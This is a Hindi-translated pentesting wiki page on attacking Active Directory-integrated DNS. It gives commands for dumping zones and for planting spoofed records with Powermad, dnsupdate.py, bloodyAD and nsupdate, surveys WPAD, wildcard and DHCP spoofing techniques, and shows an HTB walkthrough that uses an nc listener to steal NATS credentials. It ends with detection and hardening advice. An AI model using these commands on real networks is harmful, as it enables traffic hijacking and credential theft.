# <span class="translation-source-anchor" id="ad-dns-records"></span>AD DNS रिकॉर्ड

{{#include ../../banners/hacktricks-training.md}}

डिफ़ॉल्ट रूप से, Active Directory में **कोई भी उपयोगकर्ता** Domain या Forest DNS ज़ोन में **सभी DNS रिकॉर्ड की गणना** कर सकता है। यह ज़ोन ट्रांसफ़र जैसा है (उपयोगकर्ता AD परिवेश में DNS ज़ोन के चाइल्ड ऑब्जेक्ट सूचीबद्ध कर सकते हैं)।

यह टूल [**adidnsdump**](https://github.com/dirkjanm/adidnsdump) आंतरिक नेटवर्क की टोही के उद्देश्य से ज़ोन के **सभी DNS रिकॉर्ड** की **गणना** और **निर्यात** करने की सुविधा देता है आंतरिक नेटवर्क की।<sup>[[4]](#references)</sup>

```bash
git clone https://github.com/dirkjanm/adidnsdump
cd adidnsdump
pip install .

# Enumerate the default zone and resolve the "hidden" records
adidnsdump -u domain_name\\username ldap://10.10.10.10 -r

# Quickly list every zone (DomainDnsZones, ForestDnsZones, legacy zones,…)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --print-zones

# Dump a specific zone (e.g. ForestDnsZones)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --zone _msdcs.domain.local -r

cat records.csv
```

>  adidnsdump v1.4.0 (अप्रैल 2025) में JSON/Greppable (`--json`) आउटपुट, मल्टी-थ्रेडेड DNS रिज़ॉल्यूशन और LDAPS से बाइंड करते समय TLS 1.2/1.3 के लिए समर्थन जोड़ा गया है  

अधिक जानकारी के लिए पढ़ें [https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="creating--modifying-records-adidns-spoofing"></span>रिकॉर्ड बनाना / संशोधित करना (ADIDNS स्पूफ़िंग)

क्योंकि **प्रमाणित उपयोगकर्ता** समूह को डिफ़ॉल्ट रूप से ज़ोन DACL पर **चाइल्ड बनाने** की अनुमति होती है, इसलिए कोई भी डोमेन खाता (या कंप्यूटर खाता) अतिरिक्त रिकॉर्ड पंजीकृत कर सकता है। इसका इस्तेमाल ट्रैफ़िक हाईजैक करने, NTLM रिले के लिए बाध्य करने या पूरे डोमेन पर नियंत्रण हासिल करने के लिए किया जा सकता है।

### PowerMad / Invoke-DNSUpdate (PowerShell)

```powershell
Import-Module .\Powermad.ps1

# Add A record evil.domain.local → attacker IP
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Verbose

# Delete it when done
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Delete -Verbose
```

### <span class="translation-source-anchor" id="impacket--dnsupdatepy--python"></span>Impacket – dnsupdate.py (Python)

```bash
# add/replace an A record via secure dynamic-update
python3 dnsupdate.py -u 'DOMAIN/user:Passw0rd!' -dc-ip 10.10.10.10 -action add -record evil.domain.local -type A -data 10.10.14.37
```

*(dnsupdate.py, Impacket ≥0.12.0 के साथ आता है)*

### BloodyAD

```bash
bloodyAD -u DOMAIN\\user -p 'Passw0rd!' --host 10.10.10.10 dns add A evil 10.10.14.37
```

---

## <span class="translation-source-anchor" id="common-attack-primitives"></span>आम हमलावर तकनीकें

1. **वाइल्डकार्ड रिकॉर्ड** – `*.<zone>` AD DNS सर्वर को LLMNR/NBNS स्पूफ़िंग जैसा, पूरे एंटरप्राइज़ में प्रतिक्रिया देने वाला सर्वर बना देता है। इसका दुरुपयोग NTLM हैश कैप्चर करने या उन्हें LDAP/SMB पर रिले करने के लिए किया जा सकता है। (इसके लिए WINS-lookup बंद होना आवश्यक है।)<sup>[[1]](#references)</sup>    
2. **WPAD हाईजैक** – `wpad` (या हमलावर के होस्ट की ओर इंगित करने वाला **NS** रिकॉर्ड, ताकि Global-Query-Block-List को बायपास किया जा सके) जोड़ें और क्रेडेंशियल हासिल करने के लिए बाहर जाने वाले HTTP अनुरोधों को पारदर्शी रूप से प्रॉक्सी करें। Microsoft ने वाइल्डकार्ड/DNAME बायपास को पैच किया (CVE-2018-8320), लेकिन **NS-records अब भी काम करते हैं**।<sup>[[1]](#references)</sup>    
3. **पुरानी प्रविष्टि पर कब्ज़ा** – उस IP पते पर दावा करें जो पहले किसी वर्कस्टेशन का था, और उससे जुड़ी DNS प्रविष्टि अब भी उसी पते पर रिज़ॉल्व होगी। इससे DNS को छुए बिना संसाधन-आधारित प्रतिबंधित प्रत्यायोजन या Shadow Credentials हमले संभव हो जाते हैं।    
4. **DHCP → DNS स्पूफ़िंग** – डिफ़ॉल्ट Windows DHCP+DNS तैनाती में, उसी सबनेट पर मौजूद अनधिकृत हमलावर जाली DHCP अनुरोध भेजकर किसी भी मौजूदा A रिकॉर्ड (डोमेन कंट्रोलर सहित) को ओवरराइट कर सकता है; ये अनुरोध डायनेमिक DNS अपडेट शुरू करते हैं (Akamai “DDSpoof”, 2023)।  इससे Kerberos/LDAP के बीच मशीन-इन-द-मिडल हमला संभव होता है और पूरा डोमेन हमलावर के नियंत्रण में जा सकता है।<sup>[[2]](#references)</sup>    
5. **Certifried (CVE-2022-26923)** – अपने नियंत्रण वाले मशीन खाते का `dNSHostName` बदलें, उससे मेल खाता A रिकॉर्ड पंजीकृत करें, फिर DC का रूप धारण करने के लिए उस नाम का प्रमाणपत्र माँगें। **Certipy** या **BloodyAD** जैसे टूल इस पूरी प्रक्रिया को स्वचालित करते हैं।  

[क्रमबद्ध लक्ष्य जानकारी](../ntlm/README.md#ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073) वाला AD DNS रिकॉर्ड सशर्त रिले चेन का हिस्सा हो सकता है: कॉलर के पास रिकॉर्ड बनाने के अधिकार होने चाहिए, ऐसा बाध्यकारी मार्ग होना चाहिए जिससे लक्ष्य कंप्यूटर उस नाम से प्रमाणित हो, और ऐसा रिले गंतव्य होना चाहिए जो उस प्रमाणीकरण को स्वीकार करे। गंतव्य प्रोटोकॉल का अलग से आकलन करें; आने वाले कनेक्शन पर SMB साइनिंग से अपने-आप यह तय नहीं होता कि HTTPS WinRM गंतव्य रिले स्वीकार करता है या नहीं। पैच स्तर, नाम प्रबंधन, Extended Protection और सेवा कॉन्फ़िगरेशन से परिणाम बदल सकता है।

---

### <span class="translation-source-anchor" id="internal-service-hijacking-via-stale-dynamic-records-nats-case-study"></span>पुराने डायनेमिक रिकॉर्ड के ज़रिए आंतरिक सेवाओं का हाईजैक (NATS केस स्टडी)

जब डायनेमिक अपडेट सभी प्रमाणित उपयोगकर्ताओं के लिए खुले रहते हैं, तो **डी-रजिस्टर किए गए सेवा नाम पर फिर से दावा किया जा सकता है और उसे हमलावर के इन्फ्रास्ट्रक्चर की ओर निर्देशित किया जा सकता है**। Mirage HTB DC में DNS scavenging के बाद होस्टनेम `nats-svc.mirage.htb` उजागर हो गया, इसलिए कोई भी कम विशेषाधिकार वाला उपयोगकर्ता यह कर सकता था:<sup>[[3]](#references)</sup>

1. **पुष्टि करें कि रिकॉर्ड मौजूद नहीं है** और `dig` से SOA जानें:

```bash
dig @dc01.mirage.htb nats-svc.mirage.htb
```

2. **रिकॉर्ड को फिर से बनाएँ** और उसे अपने नियंत्रण वाले बाहरी/VPN इंटरफ़ेस की ओर निर्देशित करें:

```bash
nsupdate
> server 10.10.11.78
> update add nats-svc.mirage.htb 300 A 10.10.14.2
> send
```

3. **प्लेनटेक्स्ट सेवा का प्रतिरूपण करें**। NATS क्लाइंट क्रेडेंशियल भेजने से पहले एक `INFO { ... }` बैनर देखने की अपेक्षा करते हैं, इसलिए वास्तविक ब्रोकर से वैध बैनर की नकल करना ही गोपनीय जानकारी हासिल करने के लिए पर्याप्त है:

```bash
# Capture a single INFO line from the real service and replay it to victims
nc 10.10.11.78 4222 | head -1 | nc -lnvp 4222
```

हाइजैक किए गए नाम को रिज़ॉल्व करने वाला कोई भी क्लाइंट तुरंत अपना JSON `CONNECT` फ़्रेम (जिसमें `"user"`/`"pass"` शामिल हैं) लिसनर को लीक कर देगा। हमलावर होस्ट पर आधिकारिक `nats-server -V` बाइनरी चलाने, उसके लॉग से रेडैक्शन हटाने, या Wireshark से सेशन को सूँघने पर वही प्लेनटेक्स्ट क्रेडेंशियल मिलते हैं, क्योंकि TLS वैकल्पिक था।

4. **पकड़े गए क्रेडेंशियल से आगे बढ़ें** – Mirage में चुराए गए NATS खाते से JetStream का ऐक्सेस मिला, जिससे पुराने प्रमाणीकरण इवेंट उजागर हुए जिनमें दोबारा इस्तेमाल किए जा सकने वाले AD उपयोगकर्ता नाम/पासवर्ड मौजूद थे।

यह तरीका उन सभी AD-एकीकृत सेवाओं पर लागू होता है जो असुरक्षित TCP हैंडशेक पर निर्भर हैं (HTTP APIs, RPC, MQTT, आदि): DNS रिकॉर्ड हाइजैक होते ही हमलावर सेवा बन जाता है।
ब्रोकर-साइड एन्यूमरेशन और रिटेन्ड-मैसेज वर्कफ़्लो के लिए, [NATS / JetStream पेंटेस्टिंग](../../network-services-pentesting/4222-pentesting-nats.md) देखें।

---

## <span class="translation-source-anchor" id="detection--hardening"></span>पहचान और सुरक्षा सुदृढ़ीकरण

* संवेदनशील ज़ोन पर **प्रमाणित उपयोगकर्ताओं** को *सभी चाइल्ड ऑब्जेक्ट बनाने* का अधिकार न दें और डायनेमिक अपडेट DHCP द्वारा उपयोग किए जाने वाले समर्पित खाते को सौंपें।
* यदि डायनेमिक अपडेट आवश्यक हों, तो ज़ोन को **केवल सुरक्षित** पर सेट करें और DHCP में **Name Protection** सक्षम करें, ताकि केवल स्वामी कंप्यूटर ऑब्जेक्ट ही अपना रिकॉर्ड ओवरराइट कर सके।
* DNS Server इवेंट ID 257/252 (डायनेमिक अपडेट), 770 (ज़ोन ट्रांसफ़र) और `CN=MicrosoftDNS,DC=DomainDnsZones` पर LDAP राइट की निगरानी करें।
* खतरनाक नामों (`wpad`, `isatap`, `*`) को जानबूझकर सुरक्षित रिकॉर्ड या Global Query Block List के ज़रिए ब्लॉक करें।
* DNS सर्वरों को पैच किया हुआ रखें – उदाहरण के लिए, RCE बग CVE-2024-26224 और CVE-2024-26231 को **CVSS 9.8** रेटिंग मिली और वे Domain Controllers के विरुद्ध दूरस्थ रूप से शोषण योग्य हैं।  



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [ADIDNS पर फिर से नज़र: WPAD, GQBL और अन्य](https://www.netspi.com/blog/technical-blog/network-pentesting/adidns-revisited/) (2018, वाइल्डकार्ड/WPAD हमलों के लिए आज भी वास्तविक मानक संदर्भ)
- [2] [DHCP DNS डायनेमिक अपडेट का दुरुपयोग करके DNS रिकॉर्ड्स को स्पूफ़ करना](https://www.akamai.com/blog/security-research/spoofing-dns-by-abusing-dhcp) (दिसंबर 2023)
- [3] [HackTheBox Mirage: NFS लीक, डायनेमिक DNS दुरुपयोग, NATS क्रेडेंशियल चोरी, JetStream रहस्य और Kerberoasting की कड़ी](https://0xdf.gitlab.io/2025/11/22/htb-mirage.html)
- [4] [ज़ोन में प्रवेश: adidnsdump का उपयोग करके Active Directory DNS डंप करना](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)
{{#include ../../banners/hacktricks-training.md}}
